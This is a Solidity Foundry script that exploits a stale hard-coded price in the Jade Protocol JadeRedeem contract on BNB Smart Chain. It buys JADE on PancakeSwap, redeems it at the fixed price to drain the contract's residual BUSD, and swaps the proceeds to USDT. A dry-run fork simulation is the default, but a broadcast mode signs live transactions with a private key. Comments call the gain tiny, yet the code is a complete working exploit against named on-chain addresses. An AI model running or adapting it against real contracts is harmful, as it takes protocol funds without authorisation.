// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-423 Jade Protocol BSC JadeRedeem stale-price dust extraction.
// DEFAULT IS DRY-RUN / FORK SIMULATION. Broadcast requires run.sh --broadcast,
// CONFIRM_BROADCAST=YES and PRIVATE_KEY from env only. Keys are never stored/printed.
// NO-GO ECONOMICALLY: hard-capped at ~$0.032 gross (<$5); package kept auditable/reproducible.

interface Vm {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function load(address target, bytes32 slot) external view returns (bytes32);
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IJadeRedeem {
    function redeemJade(uint256 amountToRedeem, uint256 slippage) external;
    function jade() external view returns (address);
    function stable() external view returns (address);
    function jadePriceInUsd() external view returns (uint256);
    function priceDecimals() external view returns (uint256);
    function vaultPct() external view returns (uint256);
    function burnVault() external view returns (address);
    function burnWallet() external view returns (address);
}

interface IPancakeRouterV2 {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory amounts);
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline) external payable returns (uint256[] memory amounts);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}

contract JadeRedeemDust {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant JADE   = 0x7ad7242A99F21aa543F9650A56D141C57e4F6081;
    address constant BUSD   = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant USDT   = 0x55d398326f99059fF775485246999027B3197955;
    address constant WBNB   = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant REDEEM = 0x169169A50d9a8fbF99EDacF9aA10297e2b3C92DD;
    address constant IMPL   = 0x06F43796d0193C3949921CB904A26Bab558636DB;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    bytes32 constant H_REDEEM = 0x2a8ff25215bc559bff850acd857367c4e2d75039c060ecd605c4d1eb4b2f3141;
    bytes32 constant H_IMPL   = 0xf250ffc20d086003ae76a146d51ff863ef9ad5a62f7808a4f4dcb85139f838a1;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);

    function _codeHash(address a) internal view returns (bytes32 h) {
        assembly { h := extcodehash(a) }
    }

    function _preflightLive() internal view {
        require(block.chainid == 56, "wrong chain: expected BSC 56");
        require(_codeHash(REDEEM) == H_REDEEM, "JadeRedeem proxy code changed");
        require(_codeHash(IMPL) == H_IMPL, "JadeRedeem impl code changed");
        require(address(uint160(uint256(vm.load(REDEEM, IMPL_SLOT)))) == IMPL, "EIP-1967 impl changed");
        require(IJadeRedeem(REDEEM).jade() == JADE, "jade token changed");
        require(IJadeRedeem(REDEEM).stable() == BUSD, "stable token changed");
        require(IJadeRedeem(REDEEM).jadePriceInUsd() == 835, "price changed");
        require(IJadeRedeem(REDEEM).priceDecimals() == 2, "priceDecimals changed");
        require(IJadeRedeem(REDEEM).vaultPct() == 10000, "vaultPct changed");
        require(IERC20(BUSD).balanceOf(REDEEM) >= 32_000_000_000_000_000, "residual drained/changed");
    }

    function _execute(address actor) internal {
        IJadeRedeem redeem = IJadeRedeem(REDEEM);
        IPancakeRouterV2 router = IPancakeRouterV2(ROUTER);
        uint256 bal = IERC20(BUSD).balanceOf(REDEEM);
        uint256 jadeNeed = (bal * 100) / (835 * 1e9);
        require(jadeNeed > 0, "zero jadeNeed");
        uint256 expectedBusd = (jadeNeed * 835 * 1e9) / 100;
        require(expectedBusd <= bal, "redeem exceeds balance");

        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WBNB; pathBuy[1] = JADE;
        uint256 bnbCost = router.getAmountsIn(jadeNeed, pathBuy)[0];
        uint256 bnbBefore = actor.balance;
        router.swapETHForExactTokens{value: bnbCost}(jadeNeed, pathBuy, actor, block.timestamp);
        uint256 spent = bnbBefore - actor.balance;
        if (spent == 0) spent = bnbCost; // during broadcast balance checks may be deferred; report quoted cost
        require(IERC20(JADE).balanceOf(actor) >= jadeNeed, "JADE acquisition shortfall");

        if (IERC20(JADE).allowance(actor, REDEEM) < jadeNeed) {
            IERC20(JADE).approve(REDEEM, type(uint256).max);
        }
        redeem.redeemJade(jadeNeed, 0);
        uint256 busdOut = IERC20(BUSD).balanceOf(actor);
        require(busdOut >= expectedBusd, "BUSD payout shortfall");

        address[] memory pathSell = new address[](2);
        pathSell[0] = BUSD; pathSell[1] = USDT;
        IERC20(BUSD).approve(ROUTER, type(uint256).max);
        uint256 usdtBefore = IERC20(USDT).balanceOf(actor);
        router.swapExactTokensForTokens(busdOut, 0, pathSell, actor, block.timestamp);
        uint256 usdtOut = IERC20(USDT).balanceOf(actor) - usdtBefore;

        emit log_named_uint("jade_need_raw", jadeNeed);
        emit log_named_uint("expected_busd_out_wei", expectedBusd);
        emit log_named_uint("jade_bnb_cost_wei", bnbCost);
        emit log_named_uint("usdt_out_wei", usdtOut);
        emit log_named_uint("residual_after_wei", IERC20(BUSD).balanceOf(REDEEM));
    }

    function run() external {
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL env required");
        bool dryRun = vm.envOr("DRY_RUN", true);
        if (dryRun) {
            vm.createSelectFork(rpc);
            _preflightLive();
            address attacker = address(0xA11CE);
            vm.deal(attacker, 0.01 ether);
            vm.startPrank(attacker, attacker);
            emit log_named_string("mode", "DRY_RUN_FORK_SIMULATION_ONLY_NO_BROADCAST");
            emit log_named_uint("chain_id", block.chainid);
            emit log_named_uint("fork_block", block.number);
            _execute(attacker);
            vm.stopPrank();
            return;
        }
        _preflightLive();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(sender != address(0), "bad PRIVATE_KEY");
        emit log_named_string("mode", "BROADCAST");
        emit log_named_uint("chain_id", block.chainid);
        emit log_named_uint("signer_balance_wei", sender.balance);
        vm.startBroadcast(pk);
        _execute(sender);
        vm.stopBroadcast();
    }
}
